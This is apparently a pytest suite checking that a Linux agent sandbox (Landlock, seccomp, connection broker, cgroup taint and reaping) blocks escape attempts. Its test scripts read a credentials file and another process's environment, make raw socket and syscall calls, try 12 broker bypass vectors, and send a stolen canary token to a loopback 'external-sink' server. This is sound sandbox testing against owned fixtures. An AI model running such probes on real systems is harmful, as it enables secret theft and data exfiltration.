"""Live worker & REPL isolation tests for HARNESS-KERNEL-FLOOR-EBPF-1 (broker-v6).

Verifies:
1. Default-False ``broker_v6_kernel_floor`` feature flag & ``runtime_flags.spec.yaml`` parity.
2. Monotone lowering from userspace ``src/tool_policy.py`` (``177fef8d``) into ``BrokerV6Policy``.
3. Fail-closed behavior on unavailable host capabilities and corrupt shim specs.
4. Real Linux kernel enforcement (Landlock ABI >= 4 writable-root + deny-path + TCP netdeny
   + extended seccomp-bpf ``socket/connect/chmod/io_uring/ptrace/unshare``) vs unsandboxed control.
5. Exact-endpoint ``SCM_RIGHTS`` broker with 12 adversarial negative bypass vectors (hostnames,
   ``::ffff:127.0.0.1``, ``AF_UNSPEC``, wrong port, ancillary FD injection, etc.).
6. Spawned child processes, ``setsid()`` detached children, and forked IPC siblings (pipe/FIFO):
   - Inherited Landlock + seccomp denials on unauthorized filesystem write/read/chmod and raw sockets.
   - Irreversible cgroup-wide taint propagation blocking external brokered egress from BOTH a
     forked IPC sibling AND a ``setsid()`` detached child (``EPERM``), while keeping an explicit
     ``taint_exempt`` internal perimeter reachable.
   - Atomic ``cgroup.kill`` reaping of detached ``setsid()`` orphans (0 survivors).
7. Live ``REPLEnvironment`` integration (``_run_python_code`` & ``_run_shell``) behind the flag.
"""

from __future__ import annotations

import http.server
import json
import os
import subprocess
import sys
import textwrap
import threading
import time
from pathlib import Path

import pytest

from src.features import Features, reset_features
from src.repl_environment import REPLEnvironment, broker_v6
from src.repl_environment.broker_v6 import (
    BrokerV6Endpoint,
    BrokerV6Policy,
    BrokerV6PolicyRefused,
    BrokerV6Unavailable,
    lower_policy_chain_to_broker_v6,
    probe_broker_v6_capabilities,
    run_contained,
)
from src.repl_environment.exec_containment import child_env
from src.tool_policy import TOOL_GROUPS, PolicyLayer

ALL_TOOLS = frozenset(
    {
        "list_dir",
        "read_file",
        "search_files",
        "write_file",
        "edit_file",
        "run_shell",
        "web_fetch",
        "web_search",
        "calculate",
    }
)


@pytest.fixture(scope="module")
def b6_caps():
    broker_v6.reset_capability_cache()
    caps = probe_broker_v6_capabilities(force=True)
    if not caps["broker_v6_ready"]:
        pytest.skip(f"host cannot enforce broker-v6 kernel floor: {caps}")
    return caps


@pytest.fixture
def flags(monkeypatch):
    def _set(**kw):
        for name, on in kw.items():
            monkeypatch.setenv("ORCHESTRATOR_" + name.upper(), "1" if on else "0")
        reset_features()
        broker_v6.reset_capability_cache()

    yield _set
    monkeypatch.undo()
    reset_features()
    broker_v6.reset_capability_cache()


@pytest.fixture
def mock_http_server():
    """Factory yielding owned loopback HTTP servers recording every request."""
    servers = []

    def _spawn(label: str):
        hits: list[dict[str, str]] = []

        class _Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                hits.append({"label": label, "path": self.path, "peer": self.client_address[0]})
                body = json.dumps({"ok": True, "label": label}).encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(body)))
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *args):
                pass

        srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        servers.append(srv)
        return srv.server_port, hits

    yield _spawn
    for srv in servers:
        srv.shutdown()
        srv.server_close()


# ── 1. Flag & Tool-Policy Lowering Tests ────────────────────────────────────


def test_flag_defaults_false_and_spec_contains_entry(flags):
    assert Features().broker_v6_kernel_floor is False
    assert broker_v6.broker_v6_flag_enabled() is False
    spec_text = (Path(__file__).resolve().parents[2] / "orchestration" / "runtime_flags.spec.yaml").read_text(
        encoding="utf-8"
    )
    assert "  broker_v6_kernel_floor: baseline" in spec_text
    flags(broker_v6_kernel_floor=True)
    assert broker_v6.broker_v6_flag_enabled() is True


def test_lowering_from_tool_policy_enforces_monotone_narrowing(tmp_path):
    work = tmp_path / "work"
    work.mkdir()
    ep = BrokerV6Endpoint("127.0.0.1", 18080)

    # 1. deny group:all followed by allow group:all -> empty -> execution_refused
    refused = lower_policy_chain_to_broker_v6(
        [
            PolicyLayer(name="global", deny=frozenset({"group:all"})),
            PolicyLayer(name="later", allow=frozenset({"group:all"})),
        ],
        ALL_TOOLS,
        writable_roots=[str(work)],
        allow_endpoints=[ep],
        deny_credentials=False,
    )
    assert refused.execution_refused is True
    assert refused.writable_roots == ()
    assert refused.allow_endpoints == ()
    with pytest.raises(BrokerV6PolicyRefused):
        run_contained(
            ["python3", "-c", "print('SHOULD-NOT-RUN')"],
            policy=refused,
            cwd=str(work),
            env=child_env(task_id="refused"),
        )

    # 2. deny group:write -> writable_roots stripped even if caller passed them
    ro_policy = lower_policy_chain_to_broker_v6(
        [PolicyLayer(name="role:reader", allow=frozenset({"group:read", "web_fetch"}))],
        ALL_TOOLS,
        writable_roots=[str(work)],
        allow_endpoints=[ep],
        deny_credentials=False,
    )
    assert ro_policy.execution_refused is False
    assert ro_policy.writable_roots == ()
    assert ro_policy.allow_endpoints == (ep,)
    assert ro_policy.policy_provenance["write_allowed"] is False
    assert ro_policy.policy_provenance["web_allowed"] is True

    # 3. context no_web + read_only strips BOTH writable_roots and allow_endpoints
    locked = lower_policy_chain_to_broker_v6(
        [PolicyLayer(name="role:coder", allow=frozenset({"group:all"}))],
        ALL_TOOLS,
        writable_roots=[str(work)],
        allow_endpoints=[ep],
        context={"read_only": True, "no_web": True},
        deny_credentials=False,
    )
    assert locked.writable_roots == ()
    assert locked.allow_endpoints == ()


def test_fail_closed_when_host_unavailable_or_spec_corrupt(tmp_path, monkeypatch):
    monkeypatch.setattr(
        broker_v6,
        "probe_broker_v6_capabilities",
        lambda **kw: {"landlock_abi": 0, "shim_probe_rc": 2, "broker_v6_ready": False},
    )
    with pytest.raises(BrokerV6Unavailable):
        run_contained(
            ["python3", "-c", "print('RAN')"],
            policy=BrokerV6Policy(),
            cwd=str(tmp_path),
            env=child_env(task_id="unavail"),
        )

    bad_spec = tmp_path / "corrupt.json"
    bad_spec.write_text("{not valid json", encoding="utf-8")
    proc = subprocess.run(
        [sys.executable, "-c", broker_v6.shim_source(), str(bad_spec), "--", "python3", "-c", "print('RAN')"],
        capture_output=True,
        text=True,
        timeout=20,
    )
    assert proc.returncode == 126
    assert "RAN" not in proc.stdout
    assert broker_v6.shim_failure_note(proc.returncode, proc.stderr) is not None


# ── 2. Live Kernel Filesystem + Syscall Isolation (with Unsandboxed Control) ─


def test_live_worker_filesystem_writable_root_and_syscall_denials(b6_caps, tmp_path, mock_http_server):
    work = tmp_path / "work"
    work_scratch = work / "scratch"
    outside = tmp_path / "outside"
    vault = tmp_path / "vault"
    nested_secret = work / "nested_secret"
    for d in (work, work_scratch, outside, vault, nested_secret):
        d.mkdir(parents=True)

    sentinel = outside / "sentinel.txt"
    sentinel.write_text("UNCHANGED", encoding="utf-8")
    sentinel_mode_before = sentinel.stat().st_mode

    vault_file = vault / "creds.txt"
    vault_file.write_text("CANARY-VAULT-SECRET", encoding="utf-8")
    nested_file = nested_secret / "token.txt"
    nested_file.write_text("CANARY-NESTED-SECRET", encoding="utf-8")

    port, hits = mock_http_server("raw-target")
    peer = subprocess.Popen(
        [sys.executable, "-c", "import time; time.sleep(60)"],
        env={"PATH": os.environ.get("PATH", ""), "PEER_SECRET": "CANARY-PEER-ENV"},
    )
    script = work / "probe_fs_sys.py"
    script.write_text(
        textwrap.dedent(
            f"""
            import ctypes, errno, json, os, socket, sys

            out = {{}}
            def check(name, fn):
                try:
                    fn()
                    out[name] = "ALLOWED"
                except PermissionError:
                    out[name] = "EACCES"
                except OSError as e:
                    out[name] = errno.errorcode.get(e.errno, str(e.errno))

            # Allowed write inside writable_root/sub (not containing denied nested_secret)
            sub = {str(work / "scratch")!r}
            check("inside_mkdir_write", lambda: (os.makedirs(sub, exist_ok=True), open(os.path.join(sub, "ok.txt"), "w").write("yes")))
            # Unauthorized outside FS mutations
            check("outside_write", lambda: open({str(sentinel)!r}, "a").write("BAD"))
            check("outside_create", lambda: open({str(outside / "escape.txt")!r}, "w").write("BAD"))
            check("outside_unlink", lambda: os.unlink({str(sentinel)!r}))
            check("outside_chmod", lambda: os.chmod({str(sentinel)!r}, 0o600))
            # Denied paths (both external vault and nested inside writable_root)
            check("vault_read", lambda: open({str(vault_file)!r}).read())
            check("nested_secret_read", lambda: open({str(nested_file)!r}).read())
            # Foreign /proc/<peer>/environ
            check("peer_proc_environ", lambda: open("/proc/{peer.pid}/environ", "rb").read(16))
            # Raw sockets + syscalls
            check("raw_tcp4_connect", lambda: socket.create_connection(("127.0.0.1", {port}), timeout=2).close())
            check("raw_udp4_socket", lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM).close())
            check("raw_tcp6_socket", lambda: socket.socket(socket.AF_INET6, socket.SOCK_STREAM).close())
            check("raw_unix_socket", lambda: socket.socket(socket.AF_UNIX, socket.SOCK_STREAM).close())

            libc = ctypes.CDLL(None, use_errno=True)
            def raw_connect_fd():
                a, b = socket.socketpair(socket.AF_UNIX, socket.SOCK_SEQPACKET)
                try:
                    nr = 42 if os.uname().machine == "x86_64" else 203
                    rc = libc.syscall(nr, a.fileno(), 0, 0)
                    if rc < 0:
                        e = ctypes.get_errno()
                        raise OSError(e, os.strerror(e))
                finally:
                    a.close(); b.close()
            check("raw_connect_syscall", raw_connect_fd)

            def raw_io_uring():
                rc = libc.syscall(425, 0, 0)
                if rc < 0:
                    e = ctypes.get_errno()
                    raise OSError(e, os.strerror(e))
            check("io_uring_setup", raw_io_uring)

            def af_unix_pair():
                a, b = socket.socketpair(socket.AF_UNIX, socket.SOCK_STREAM)
                a.send(b"hi"); assert b.recv(2) == b"hi"; a.close(); b.close()
            check("socketpair_unix", af_unix_pair)

            print(json.dumps(out))
            """
        ),
        encoding="utf-8",
    )

    try:
        # Unsandboxed control proves every attack succeeds without broker-v6
        ctrl_out_file = outside / "ctrl_sentinel.txt"
        ctrl_out_file.write_text("ok", encoding="utf-8")
        ctrl = subprocess.run(
            [sys.executable, "-c", f"import socket; socket.create_connection(('127.0.0.1', {port}), timeout=2).close(); open({str(vault_file)!r}).read(); print('CTRL_OK')"],
            capture_output=True,
            text=True,
            timeout=15,
        )
        assert ctrl.returncode == 0 and "CTRL_OK" in ctrl.stdout
        hits.clear()

        policy = BrokerV6Policy(
            writable_roots=(str(work),),
            deny_paths=(str(vault), str(nested_secret)),
            allow_endpoints=(),
            hide_foreign_proc=True,
        )
        res = run_contained(
            ["python3", str(script)],
            policy=policy,
            cwd=str(work),
            env=child_env(task_id="b6-fs-sys"),
        )
        assert res.returncode == 0, res.stderr
        got = json.loads(res.stdout)
        assert got["inside_mkdir_write"] == "ALLOWED", got
        assert got["socketpair_unix"] == "ALLOWED", got
        for denied_key in (
            "outside_write",
            "outside_create",
            "outside_unlink",
            "outside_chmod",
            "vault_read",
            "nested_secret_read",
            "peer_proc_environ",
            "raw_tcp4_connect",
            "raw_udp4_socket",
            "raw_tcp6_socket",
            "raw_unix_socket",
            "raw_connect_syscall",
            "io_uring_setup",
        ):
            assert got[denied_key] == "EACCES", (denied_key, got)

        assert sentinel.read_text(encoding="utf-8") == "UNCHANGED"
        assert sentinel.stat().st_mode == sentinel_mode_before
        assert not (outside / "escape.txt").exists()
        assert hits == []
    finally:
        peer.kill()
        peer.wait(timeout=5)


# ── 3. Exact-Endpoint SCM_RIGHTS Broker + 12 Negative Bypass Vectors ────────


def test_broker_v6_exact_endpoint_allowlist_and_12_negative_cases(b6_caps, tmp_path, mock_http_server):
    work = tmp_path / "work"
    work.mkdir()
    allow_port, allow_hits = mock_http_server("allow-api")
    forbid_port, forbid_hits = mock_http_server("forbid-api")

    script = work / "probe_broker.py"
    script.write_text(
        textwrap.dedent(
            f"""
            import array, json, os, socket

            fd = int(os.environ["EPYC_BROKER_V6_FD"])
            ctrl = socket.socket(fileno=fd)

            def req_raw(payload, anc=None):
                ctrl.setblocking(True)
                if anc:
                    ctrl.sendmsg([json.dumps(payload).encode()], anc)
                else:
                    ctrl.send(json.dumps(payload).encode())
                data, recv_anc, flags, _ = ctrl.recvmsg(4096, socket.CMSG_SPACE(16))
                body = json.loads(data.decode())
                fds = []
                for level, kind, raw in recv_anc:
                    if level == socket.SOL_SOCKET and kind == socket.SCM_RIGHTS:
                        a = array.array("i"); a.frombytes(raw[:len(raw) - (len(raw) % a.itemsize)]); fds.extend(a.tolist())
                return body, fds

            negatives = [
                ["127.0.0.1", {forbid_port}],
                ["127.0.0.1", 8000],
                ["localhost", {allow_port}],
                ["127.0.0.2", {allow_port}],
                ["::1", {allow_port}],
                ["::ffff:127.0.0.1", {allow_port}],
                ["198.51.100.66", {allow_port}],
                ["127.0.0.1", str({allow_port})],
                ["127.0.0.1", {allow_port}, 1],
                {{"op": "connect", "host": "127.0.0.1", "port": {allow_port}, "family": 0}},
                {{}},
                None,
            ]
            denied_count = 0
            for item in negatives:
                body, fds = req_raw(item)
                assert not body.get("ok") and not fds, (item, body, fds)
                denied_count += 1

            # 13th adversarial case: ancillary FD injection alongside a valid endpoint
            pa, pb = socket.socketpair(socket.AF_UNIX, socket.SOCK_STREAM)
            try:
                body, fds = req_raw(
                    ["127.0.0.1", {allow_port}],
                    anc=[(socket.SOL_SOCKET, socket.SCM_RIGHTS, array.array("i", [pb.fileno()]))],
                )
                assert not body.get("ok") and not fds, ("ancillary_injection", body)
                ancillary_denied = True
            finally:
                pa.close(); pb.close()

            # Valid exact endpoint request succeeds and delivers a live connected TCP FD
            body, fds = req_raw(["127.0.0.1", {allow_port}])
            assert body.get("ok") and len(fds) == 1, (body, fds)
            conn = socket.socket(fileno=fds[0])
            try:
                conn.sendall(b"GET /broker-ok HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nConnection: close\\r\\n\\r\\n")
                resp = b""
                while True:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    resp += chunk
            finally:
                conn.close()
            assert b"200 OK" in resp and b"allow-api" in resp, resp
            print(json.dumps({{"denied_negatives": denied_count, "ancillary_denied": ancillary_denied, "http_ok": True}}))
            """
        ),
        encoding="utf-8",
    )

    policy = BrokerV6Policy(
        writable_roots=(str(work),),
        deny_paths=(),
        allow_endpoints=(BrokerV6Endpoint("127.0.0.1", allow_port),),
    )
    res = run_contained(
        ["python3", str(script)],
        policy=policy,
        cwd=str(work),
        env=child_env(task_id="b6-broker"),
    )
    assert res.returncode == 0, res.stderr
    out = json.loads(res.stdout)
    assert out == {"denied_negatives": 12, "ancillary_denied": True, "http_ok": True}
    assert len(allow_hits) == 1 and allow_hits[0]["path"] == "/broker-ok"
    assert forbid_hits == []
    assert sum(1 for row in res.broker_audit if not row["allowed"]) == 13
    assert sum(1 for row in res.broker_audit if row["allowed"]) == 1


# ── 4. Live Spawned Child Processes: setsid() + IPC Siblings + Cgroup Taint ─


def test_live_setsid_and_ipc_sibling_isolation_taint_and_reaping(b6_caps, tmp_path, mock_http_server):
    """Core acceptance proof for HARNESS-KERNEL-FLOOR-EBPF-1:

    Spawns a live worker that forks:
      - an IPC sibling communicating over a pipe + FIFO,
      - a ``setsid()`` detached child running in a new session, AND
      - a detached ``setsid()`` long-running orphan.
    Verifies:
      1. Both IPC sibling and ``setsid()`` child inherit Landlock + seccomp denials on
         unauthorized filesystem writes/reads/chmod and raw sockets/connect.
      2. Reading a protected canary via the broker irreversibly taints the ENTIRE leaf cgroup.
      3. Untaint attempt is refused (``EPERM``).
      4. After taint, BOTH the IPC sibling (which received the canary over a FIFO/pipe without
         touching the protected file!) AND the ``setsid()`` detached child are DENIED egress
         to the external sink (``EPERM``), with 0 post-taint hits / 0 leaked canary bytes,
         while the explicit ``taint_exempt`` internal perimeter remains reachable.
      5. On exit, ``cgroup.kill`` atomically reaps the detached ``setsid()`` orphan (0 survivors).
    """
    work = tmp_path / "work"
    outside = tmp_path / "outside"
    vault = tmp_path / "vault"
    for d in (work, outside, vault):
        d.mkdir(parents=True)

    outside_sentinel = outside / "protected_host_file.txt"
    outside_sentinel.write_text("HOST-INTACT", encoding="utf-8")
    vault_secret = vault / "denied_secret.txt"
    vault_secret.write_text("HARD-DENIED-SECRET", encoding="utf-8")
    protected_canary = work / "sensitive_workspace_canary.txt"
    canary_value = "EPYC-CANARY-TOKEN-99421"
    protected_canary.write_text(canary_value, encoding="utf-8")

    ext_port, ext_hits = mock_http_server("external-sink")
    corp_port, corp_hits = mock_http_server("internal-perimeter")

    script = work / "worker_setsid_ipc.py"
    script.write_text(
        textwrap.dedent(
            f"""
            import array, errno, json, os, socket, subprocess, sys, time

            fd = int(os.environ["EPYC_BROKER_V6_FD"])
            ctrl = socket.socket(fileno=fd)

            def my_cgroup():
                try:
                    for line in open("/proc/self/cgroup"):
                        if line.startswith("0::"):
                            return line[3:].strip()
                except OSError:
                    return None
                return None

            def broker_call(payload):
                ctrl.setblocking(True)
                ctrl.send(json.dumps(payload).encode())
                data, anc, flags, _ = ctrl.recvmsg(65536, socket.CMSG_SPACE(16))
                body = json.loads(data.decode())
                fds = []
                for level, kind, raw in anc:
                    if level == socket.SOL_SOCKET and kind == socket.SCM_RIGHTS:
                        a = array.array("i"); a.frombytes(raw[:len(raw) - (len(raw) % a.itemsize)]); fds.extend(a.tolist())
                return body, fds

            def http_via_broker(port, path):
                body, fds = broker_call(["127.0.0.1", port])
                if not body.get("ok"):
                    return ("DENY", body.get("errno"), body.get("error"))
                s = socket.socket(fileno=fds[0])
                try:
                    s.sendall(f"GET {{path}} HTTP/1.1\\r\\nHost: 127.0.0.1\\r\\nConnection: close\\r\\n\\r\\n".encode())
                    resp = s.recv(4096)
                    return ("OK", 200 if b"200 OK" in resp else 0, resp.decode("utf-8", "replace")[:80])
                finally:
                    s.close()

            def probe_kernel_denials():
                res = {{}}
                for name, fn in (
                    ("outside_write", lambda: open({str(outside_sentinel)!r}, "a").write("X")),
                    ("outside_create", lambda: open({str(outside / "child_escape.txt")!r}, "w").write("X")),
                    ("outside_chmod", lambda: os.chmod({str(outside_sentinel)!r}, 0o600)),
                    ("vault_read", lambda: open({str(vault_secret)!r}).read()),
                    ("raw_tcp4", lambda: socket.socket(socket.AF_INET, socket.SOCK_STREAM).close()),
                    ("raw_udp4", lambda: socket.socket(socket.AF_INET, socket.SOCK_DGRAM).close()),
                    ("raw_tcp6", lambda: socket.socket(socket.AF_INET6, socket.SOCK_STREAM).close()),
                ):
                    try:
                        fn()
                        res[name] = "ALLOWED"
                    except PermissionError:
                        res[name] = "EACCES"
                    except OSError as e:
                        res[name] = errno.errorcode.get(e.errno, str(e.errno))
                return res

            report = {{"parent_pid": os.getpid(), "parent_sid": os.getsid(0), "parent_cgroup": my_cgroup()}}

            # 1. Before taint, allowlisted external endpoint works cleanly (proves test is non-vacuous)
            report["pre_taint_ext"] = http_via_broker({ext_port}, "/pre-taint")

            # 2. Parent reads protected canary through broker -> irreversibly taints ENTIRE cgroup!
            prot, _ = broker_call({{"op": "read_protected", "path": {str(protected_canary)!r}, "caller_pid": os.getpid()}})
            assert prot.get("ok") and prot.get("tainted") is True and {canary_value!r} in prot.get("content", "")
            report["protected_tainted"] = True

            # 3. Attempting to untaint must be denied with EPERM
            untaint, _ = broker_call({{"op": "untaint"}})
            report["untaint_reply"] = untaint

            # 4. Fork an IPC sibling; pass canary over a FIFO + pipe; sibling tries FS + raw net + brokered exfil
            fifo_path = {str(work / "ipc_sibling.fifo")!r}
            os.mkfifo(fifo_path, 0o600)
            r_res, w_res = os.pipe()
            sib_pid = os.fork()
            if sib_pid == 0:
                os.close(r_res)
                with open(fifo_path, "r") as fh:
                    stolen = fh.read().strip()
                sib_report = {{
                    "pid": os.getpid(),
                    "sid": os.getsid(0),
                    "cgroup": my_cgroup(),
                    "received_canary_via_fifo": stolen == {canary_value!r},
                    "kernel_denials": probe_kernel_denials(),
                    "broker_ext_after_taint": http_via_broker({ext_port}, "/exfil-sibling?c=" + stolen),
                    "broker_corp_taint_exempt": http_via_broker({corp_port}, "/corp-sibling"),
                }}
                os.write(w_res, json.dumps(sib_report).encode())
                os.close(w_res)
                os._exit(0)
            os.close(w_res)
            with open(fifo_path, "w") as fh:
                fh.write(prot["content"])
            sib_raw = b""
            while True:
                chunk = os.read(r_res, 65536)
                if not chunk:
                    break
                sib_raw += chunk
            os.close(r_res)
            os.waitpid(sib_pid, 0)
            report["ipc_sibling"] = json.loads(sib_raw.decode())

            # 5. Fork a detached setsid() child (new session leader!) trying FS + raw net + brokered exfil
            r_sid, w_sid = os.pipe()
            sid_pid = os.fork()
            if sid_pid == 0:
                os.close(r_sid)
                os.setsid()
                new_sid = os.getsid(0)
                sid_report = {{
                    "pid": os.getpid(),
                    "sid": new_sid,
                    "kernel_denials": probe_kernel_denials(),
                    "broker_ext_after_taint": http_via_broker({ext_port}, "/exfil-setsid?c=" + prot["content"]),
                    "broker_corp_taint_exempt": http_via_broker({corp_port}, "/corp-setsid"),
                }}
                os.write(w_sid, json.dumps(sid_report).encode())
                os.close(w_sid)
                os._exit(0)
            os.close(w_sid)
            sid_raw = b""
            while True:
                chunk = os.read(r_sid, 65536)
                if not chunk:
                    break
                sid_raw += chunk
            os.close(r_sid)
            os.waitpid(sid_pid, 0)
            report["setsid_child"] = json.loads(sid_raw.decode())

            # 6. Spawn a detached setsid() orphan sleeper that outlives parent -> must be reaped by cgroup.kill!
            orphan = subprocess.Popen(
                [sys.executable, "-c", "import time; time.sleep(60)"],
                start_new_session=True,
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            report["detached_orphan_pid"] = orphan.pid
            print(json.dumps(report))
            """
        ),
        encoding="utf-8",
    )

    policy = BrokerV6Policy(
        writable_roots=(str(work),),
        deny_paths=(str(vault),),
        protected_paths=(str(protected_canary),),
        allow_endpoints=(
            BrokerV6Endpoint("127.0.0.1", ext_port, taint_exempt=False),
            BrokerV6Endpoint("127.0.0.1", corp_port, taint_exempt=True),
        ),
        use_cgroup_v2=True,
        require_cgroup_v2=bool(b6_caps["cgroup_v2"]["available"]),
    )

    res = run_contained(
        ["python3", str(script)],
        policy=policy,
        cwd=str(work),
        env=child_env(task_id="b6-setsid-ipc"),
    )
    assert res.returncode == 0, res.stderr
    rep = json.loads(res.stdout)

    # Pre-taint check succeeded
    assert rep["pre_taint_ext"][0] == "OK"
    assert rep["protected_tainted"] is True
    assert res.tainted is True
    assert rep["untaint_reply"]["ok"] is False and rep["untaint_reply"]["errno"] == 1  # EPERM

    # Kernel-authenticated cgroup inheritance across parent, IPC sibling, and detached setsid() child
    # (verified from parent broker SCM_CREDENTIALS + /proc/<pid>/cgroup, since descendants are
    # Landlock-blocked from reading /proc/<pid>!).
    if b6_caps["cgroup_v2"]["available"]:
        assert res.cgroup_path is not None
        assert rep["parent_cgroup"] == res.cgroup_path
        assert rep["setsid_child"]["sid"] == rep["setsid_child"]["pid"]
        assert rep["setsid_child"]["sid"] != rep["parent_sid"]
        by_pid = {}
        for row in res.broker_audit:
            by_pid.setdefault(row["peer_pid"], []).append(row)
        for expected_pid in (rep["parent_pid"], rep["ipc_sibling"]["pid"], rep["setsid_child"]["pid"]):
            assert expected_pid in by_pid, (expected_pid, list(by_pid))
            assert all(r["peer_cgroup"] == res.cgroup_path and r["cgroup_match"] is True for r in by_pid[expected_pid])

    # Both IPC sibling and setsid() child received kernel EACCES on all FS/syscall/raw-net attacks
    assert rep["ipc_sibling"]["received_canary_via_fifo"] is True
    for actor in ("ipc_sibling", "setsid_child"):
        denials = rep[actor]["kernel_denials"]
        for k, v in denials.items():
            assert v == "EACCES", (actor, k, v)
        # Brokered egress to external sink DENIED with EPERM after cgroup taint!
        ext_verdict = rep[actor]["broker_ext_after_taint"]
        assert ext_verdict[0] == "DENY" and ext_verdict[1] == 1, (actor, ext_verdict)
        # Explicit taint_exempt internal perimeter STILL allowed
        corp_verdict = rep[actor]["broker_corp_taint_exempt"]
        assert corp_verdict[0] == "OK", (actor, corp_verdict)

    # External sink received ONLY the pre-taint hit; ZERO post-taint hits / ZERO canary leaks!
    assert len(ext_hits) == 1 and ext_hits[0]["path"] == "/pre-taint"
    assert all(canary_value not in h["path"] for h in ext_hits)
    assert len(corp_hits) == 2
    assert outside_sentinel.read_text(encoding="utf-8") == "HOST-INTACT"
    assert not (outside / "child_escape.txt").exists()

    # Detached setsid() orphan was atomically reaped by cgroup.kill!
    orphan_pid = rep["detached_orphan_pid"]
    if b6_caps["cgroup_v2"]["available"]:
        assert res.cgroup_reaped_count >= 1
        assert res.cgroup_survivors_after_kill == []
        time.sleep(0.05)
        with pytest.raises(ProcessLookupError):
            os.kill(orphan_pid, 0)


# ── 5. Live REPLEnvironment Integration Behind Default-False Flag ───────────


def test_live_repl_execution_under_broker_v6_kernel_floor_flag(b6_caps, flags, tmp_path, mock_http_server):
    secret = tmp_path / "vault" / "api.key"
    outside = tmp_path / "outside" / "host.txt"
    scratch = tmp_path / "scratch"
    secret.parent.mkdir()
    outside.parent.mkdir()
    scratch.mkdir()
    secret.write_text("REPL-SECRET-CANARY", encoding="utf-8")
    outside.write_text("UNTOUCHED", encoding="utf-8")
    port, hits = mock_http_server("repl-egress-sink")

    flags(broker_v6_kernel_floor=True)
    repl = REPLEnvironment(context="broker-v6 live repl test")
    repl._broker_v6_writable_roots = [str(scratch)]
    repl._broker_v6_deny_paths = [str(secret.parent)]

    child_code = (
        "import os, socket\n"
        "res = []\n"
        f"try:\n    open({str(outside)!r}, 'a').write('BAD')\n    res.append('W=OK')\n"
        "except PermissionError:\n    res.append('W=EACCES')\n"
        f"try:\n    open({str(secret)!r}).read()\n    res.append('R=OK')\n"
        "except PermissionError:\n    res.append('R=EACCES')\n"
        f"try:\n    socket.create_connection(('127.0.0.1', {port}), timeout=2)\n    res.append('N=OK')\n"
        "except PermissionError:\n    res.append('N=EACCES')\n"
        "print(' '.join(res))\n"
    )
    out = repl._run_python_code(
        textwrap.dedent(
            f"""
            import subprocess, sys

            child = subprocess.run(
                [sys.executable, "-c", {child_code!r}],
                start_new_session=True,
                capture_output=True,
                text=True,
            )
            print("CHILD:", child.stdout.strip(), child.stderr.strip())
            open({str(scratch / "ok.txt")!r}, "w").write("allowed")
            print("SCRATCH=OK")
            """
        )
    )
    assert "W=EACCES" in out and "R=EACCES" in out and "N=EACCES" in out, out
    assert "SCRATCH=OK" in out, out
    assert "REPL-SECRET-CANARY" not in out
    assert outside.read_text(encoding="utf-8") == "UNTOUCHED"
    assert hits == []

    # Lowered group:all deny via tool_policy.py refuses REPL shell execution fail-closed
    repl._broker_v6_policy_layers = [PolicyLayer(name="lockdown", deny=frozenset({"group:all"}))]
    repl._broker_v6_all_tools = TOOL_GROUPS["group:code"] | TOOL_GROUPS["group:read"]
    denied_shell = repl._run_shell("echo SHOULD-NOT-RUN")
    assert "BROKER-V6 KERNEL FLOOR" in denied_shell and "SHOULD-NOT-RUN" not in denied_shell
